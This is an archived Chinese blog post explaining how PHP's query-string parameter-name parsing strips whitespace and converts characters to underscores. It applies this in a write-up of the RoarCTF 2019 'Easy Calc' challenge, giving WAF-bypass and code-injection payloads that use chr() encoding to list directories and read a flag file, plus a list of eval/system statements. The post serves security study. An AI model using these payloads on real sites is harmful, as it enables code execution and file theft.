---
title: php参数名解析特性
author: Saofe1a
blog_name: Hexo
blog_url: https://saofeia.github.io/
source_url: https://saofeia.github.io/2024/10/13/php%E5%8F%82%E6%95%B0%E5%90%8D%E8%A7%A3%E6%9E%90%E7%89%B9%E6%80%A7
published_at: '2024-10-13'
archived_at: '2027-01-01'
category: 80-dev-ops
tags:
- Hexo Theme Redefine
summary: PHP需要将所有参数转换为有效的变量名，因此在解析查询字符串时，它会做两件事：1）删除空白符2）将某些字符转换为下划线（包括空格） 来看一张图 当PHP版本小于8时，如果参数中出现多次中括号[，只有第一个中括号会被转换成下划线_，其他的不变
  当PHP版本等于8时，传入的参数名中非法字符一律全部转换为了下划线 来看看例题...
license: 版权归原作者所有
content_hash: sha256:6707e020b2e588661392819787a9f04130c9073da11ef36a29148fe3d6d93e03
---

> **原文标题**：php参数名解析特性
> **作者 / 博客**：Saofe1a（[Hexo](https://saofeia.github.io/)）
> **原文链接**：<https://saofeia.github.io/2024/10/13/php%E5%8F%82%E6%95%B0%E5%90%8D%E8%A7%A3%E6%9E%90%E7%89%B9%E6%80%A7>
> **发布日期**：2024-10-13 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

PHP需要将所有参数转换为有效的变量名，因此在解析查询字符串时，它会做两件事：
1）删除空白符
2）将某些字符转换为下划线（包括空格）

来看一张图

![](./images/01.webp)

当`PHP版本小于8`时，如果参数中出现多次中括号`[`，只有第一个中括号会被转换成下划线`_`，其他的不变

当`PHP版本等于8`时，传入的参数名中非法字符一律全部转换为了下划线

来看看例题，`[RoarCTF 2019]Easy Calc`

访问`/calc.php`，得到源码

![](./images/02.webp)

当num传递的为字母时，被waf拦截（另一个waf，不是上面PHP文件设置的黑名单）

![](./images/03.webp)

这里就可以用到字符串解析特性了，对于这种get参数非常好用，在`num`前面加上`空格`或者`+号`，再测试一下就可以了

![](./images/04.webp)

由于对`'`单引号过滤，可以使用`chr()`函数绕过
这里尝试使用 `system('ls')` 获取目录时失败
用print_r(scandir(‘/‘))
`calc.php?%20num=print_r(scandir(chr(47)))`

![](./images/05.webp)

payload:`calc.php?%20num=file_get_contents(chr(47).chr(102).chr(49).chr(97).chr(103).chr(103))`

查看目录的PHP语句如下：

```iseeu
system('ls');
echo system('ls');
eval(system('ls'));
eval("echo system('ls');");

print_r(scandir('.'));
echo print_r(scandir('.'));
eval(print_r(scandir('.')));
eval("print_r(scandir('.'));");
eval("echo print_r(scandir('.'));");

var_dump(scandir('.'));
echo var_dump(scandir('.'));
eval(var_dump(scandir('.')));
eval("var_dump(scandir('.'));");
eval("echo var_dump(scandir('.'));");
```

读取文件内容的PHP语句将上面的函数改为`file_get_contents()`

当对引号进行过滤时，可以使用`chr()`拼接的方式进行过滤
